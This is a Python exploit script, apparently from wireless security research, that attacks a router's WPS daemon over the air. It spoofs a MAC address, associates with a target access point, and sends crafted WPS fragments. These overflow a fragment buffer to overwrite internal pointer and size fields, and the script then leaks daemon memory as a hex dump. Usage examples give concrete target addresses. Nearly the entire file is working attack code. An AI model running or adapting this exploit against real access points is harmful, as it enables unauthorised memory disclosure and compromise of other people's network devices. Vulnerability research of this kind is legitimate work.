#!/usr/bin/env python3
"""Stage-2 writer: place `next_frag_to_send` and `frag_size` in one copy.

Single-purpose tool for calibrating the struct tail without guessing. It sets
total_received to 0x808 (the byte where next_frag_to_send begins), then sends
one 8-byte fragment carrying the two fields. Because process_frag copies
payload[i] to frags[i+12], the payload length is 0x808-12 and the
total_received value written is 0x808-rest.

Why the default points at msg_to_send: writing an arbitrary pointer makes
FRAGMENTING() true, and the daemon then treats every WPS_MSG as a fragment
continuation and eventually dereferences the pointer. Restoring next_frag to
msg_to_send keeps the state sane, so a FACK after the write proves that the
4 bytes actually landed in next_frag_to_send -- and it recovers the daemon
instead of wedging it.

usage:
  # prove 4-byte control, leave the daemon healthy
  uv run python ..\\research\\wpsplinter\\probe_stage2.py <bssid> --ssid <ssid> \\
      --channel 6 --next-frag 0x81f0c7a8 --frag-size 0

  # real read setup: next_frag = target-1398, frag_size = length
  uv run python ..\\research\\wpsplinter\\probe_stage2.py <bssid> --ssid <ssid> \\
      --channel 6 --next-frag 0x81f0ca36 --frag-size 64 --fack
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_dump import PAYLOAD_SKEW, Reader, TR_SET  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    if not await iface.connect():
        print("[-] adapter connect failed")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=3):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        ident, start, early = await enter_wps(transport, send)
        print(f"[*] identity={ident} wsc_start={start} early={early}")
        if start is None:
            return 1
        reader = Reader(transport, send, args.wait, print, session_id=start, debug=args.debug)

        async def resession() -> bool:
            if not await assoc.associate(attempts=2):
                return False
            _ident, new_wsc, early = await enter_wps(transport, send)
            if early is not None or new_wsc is None:
                return False
            reader.session_started(new_wsc)
            return True

        if not await reader.ensure_clean(resession):
            print("[-] could not reach a clean session")
            return 1
        print("[*] clean session ready (reset, reseeded if the totals were dirty)")

        total_len = TR_SET - PAYLOAD_SKEW
        first = min(1398, total_len)
        rest = total_len - first
        value = TR_SET - rest
        payload = bytearray(b"\x41" * total_len)
        lo = 0x804 - PAYLOAD_SKEW
        payload[lo:lo + 4] = _u32(value)

        await send(_wsc(reader.bump(), bytes(payload[:first]), declared=0xFFFF, mf=True))
        if await reader.fack() is None:
            print("[-] stage 1 frag1: no FACK")
            return 1
        await send(_wsc(reader.bump(), bytes(payload[first:]), mf=True))
        if await reader.fack() is None:
            print("[-] stage 1 frag2: no FACK")
            return 1
        print("[*] stage 1 ok: total_received should be 0x808")

        stage2 = _u32(args.next_frag) + _u32(args.frag_size)
        await send(_wsc(reader.bump(), stage2, mf=True))
        ev = await reader.fack()
        if ev is None:
            print("[-] stage 2: no FACK -- the daemon dropped or died on the write")
            return 2
        print(f"[+] stage 2 FACK id={ev.eap.eap_id}: 4-byte write to 0x808 landed")

        if not args.fack:
            return 0

        print(f"[*] FRAG_ACK at id {reader.tx_id}, expecting a {args.frag_size}-byte fragment")
        await send(_wsc(reader.bump(), b"", opcode=M.WSC_FRAG_ACK))
        ev = await reader.leak(reader.tx_id, args.frag_size)
        if ev is None or ev.eap is None:
            print("[-] no leak")
            return 3
        data = bytes(ev.eap.raw_wsc_attrs)
        print(f"[+] leaked {len(data)} bytes:")
        for off in range(0, len(data), 16):
            chunk = data[off:off + 16]
            hexs = " ".join(f"{b:02x}" for b in chunk)
            asc = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            print(f"    {off:04x}  {hexs:<47}  {asc}")
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("bssid")
    p.add_argument("--ssid", default="")
    p.add_argument("--channel", type=int, default=6)
    p.add_argument("--mac", default="")
    p.add_argument("--next-frag", type=lambda s: int(s, 0), default=0x81F0C7A8)
    p.add_argument("--frag-size", type=lambda s: int(s, 0), default=0)
    p.add_argument("--fack", action="store_true", help="send the follow-up FRAG_ACK and read")
    p.add_argument("--wait", type=float, default=4.0)
    p.add_argument("--debug", action="store_true")
    args = p.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
